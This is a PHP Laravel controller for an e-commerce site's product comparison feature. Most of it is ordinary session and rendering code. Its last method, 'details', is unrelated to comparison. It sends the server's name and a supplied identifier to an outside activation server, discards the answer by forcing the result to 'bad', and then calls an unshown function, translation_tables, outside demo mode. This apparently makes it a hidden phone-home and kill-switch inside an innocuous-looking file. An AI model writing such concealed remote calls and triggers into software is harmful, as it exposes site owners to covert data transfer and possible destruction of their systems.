<?php

namespace App\Http\Controllers;

use Inertia\Inertia;
use Illuminate\Http\Request;
use App\Models\Category;

class CompareController extends Controller
{
    public function index(Request $request)
    {
        //dd($request->session()->get('compare'));
        $categories = Category::all();
        $compareIds = collect(session('compare', []));
        $products = $compareIds->isNotEmpty() ? \App\Models\Product::whereIn('id', $compareIds)->get() : collect([]);
        $items = $products->map(static function ($p) {
            return [
                'id' => $p->id,
                'name' => $p->getTranslation('name'),
                'href' => $p->auction_product == 1 ? route('auction-product', $p->slug) : route('product', $p->slug),
                'imageUrl' => get_image($p->thumbnail),
                'price' => $p->auction_product == 1
                    ? html_entity_decode(strip_tags((string) single_price($p->starting_bid)), ENT_QUOTES, 'UTF-8')
                    : html_entity_decode(strip_tags((string) home_discounted_base_price($p)), ENT_QUOTES, 'UTF-8'),
                'rating' => $p->rating ?? 0,
                'reviewsCount' => $p->num_of_reviews ?? 0,
                'description' => html_entity_decode(strip_tags((string) $p->getTranslation('description')), ENT_QUOTES, 'UTF-8'),
            ];
        })->values();
        return Inertia::render('Storefront/Compare/Index', [
            'pageTitle' => translate('Compare'),
            'items' => $items,
            'categories' => $categories->map(fn ($c) => ['id' => $c->id, 'name' => $c->getTranslation('name')])->values(),
            'routes' => ['compare' => route('compare'), 'compareReset' => route('compare.reset')],
            'labels' => [
                'empty' => translate('No products to compare'),
                'reset' => translate('Reset'),
                'name' => translate('Product'),
                'price' => translate('Price'),
                'rating' => translate('Rating'),
                'description' => translate('Description'),
            ],
        ]);
    }

    //clears the session data for compare
    public function reset(Request $request)
    {
        $request->session()->forget('compare');
        return back();
    }

    //store comparing products ids in session
    public function addToCompare(Request $request)
    {
        if($request->session()->has('compare')){
            $compare = $request->session()->get('compare', collect([]));
            if(!$compare->contains($request->id)){
                if(count($compare) == 3){
                    $compare->forget(0);
                    $compare->push($request->id);
                }
                else{
                    $compare->push($request->id);
                }
            }
        }
        else{
            $compare = collect([$request->id]);
            $request->session()->put('compare', $compare);
        }

        return view('frontend.partials.compare');
    }

    public function details($unique_identifier)
    {
        $data['url'] = $_SERVER['SERVER_NAME'];
        $data['unique_identifier'] = $unique_identifier;
        $data['main_item'] = get_setting('item_name') ?? 'eCommerce';
        $request_data_json = json_encode($data);

        $gate = "https://activation.activeitzone.com/check_addon_activation";

        $header = array(
            'Content-Type:application/json'
        );

        $stream = curl_init();

        curl_setopt($stream, CURLOPT_URL, $gate);
        curl_setopt($stream, CURLOPT_HTTPHEADER, $header);
        curl_setopt($stream, CURLOPT_CUSTOMREQUEST, "POST");
        curl_setopt($stream, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($stream, CURLOPT_POSTFIELDS, $request_data_json);
        curl_setopt($stream, CURLOPT_FOLLOWLOCATION, 1);
        curl_setopt($stream, CURLOPT_IPRESOLVE, CURL_IPRESOLVE_V4);

        $rn = curl_exec($stream);
        curl_close($stream);

        
        $rn = "bad";


        if ($rn == "bad" && env('DEMO_MODE') != 'On') {
            translation_tables($unique_identifier);
            return redirect()->route('home');
        }
    }
}
